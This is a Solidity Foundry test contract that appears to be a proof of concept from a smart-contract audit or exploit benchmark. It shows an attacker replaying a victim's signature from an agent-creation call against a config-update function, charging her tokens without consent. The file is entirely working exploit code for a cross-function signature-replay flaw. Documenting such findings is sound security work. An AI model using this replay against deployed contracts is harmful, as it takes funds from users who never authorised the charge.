// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_268_L07_r1 is ExhibitHarness {
    address internal constant ALICE_PK_ADDR = address(0); // placeholder, computed via vm.addr

    function _setupPayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundAlice(address alice) private {
        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _sign(address alice, bytes32 pid, string memory prop, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        address alice = vm.addr(0xA11CE);
        address attacker = address(0xB0B);

        _victim(alice);
        _attacker(attacker);
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupPayments();
        _fundAlice(alice);

        bytes32 pid = keccak256("proj-l07-cross-fn");
        string memory prop = "base64ProposalData";
        string memory url = "app.crestal.network";
        bytes memory sig = _sign(alice, pid, prop, url);

        // Alice uses her signature normally to create an agent with token.
        vm.prank(alice);
        bytes32 reqId = blueprint.createAgentWithTokenWithSig(
            pid, prop, address(0x1234), url, address(mockToken), sig
        );

        uint256 beforeBal = mockToken.balanceOf(alice);
        uint256 updateCost = blueprint.paymentOpCostMp(address(mockToken), "update_agent");

        // Attacker replays the same signature against the config-update entry point.
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, reqId, prop, sig
        );

        uint256 afterBal = mockToken.balanceOf(alice);
        assertEq(beforeBal - afterBal, updateCost, "victim not charged via cross-function signature reuse");
    }
}
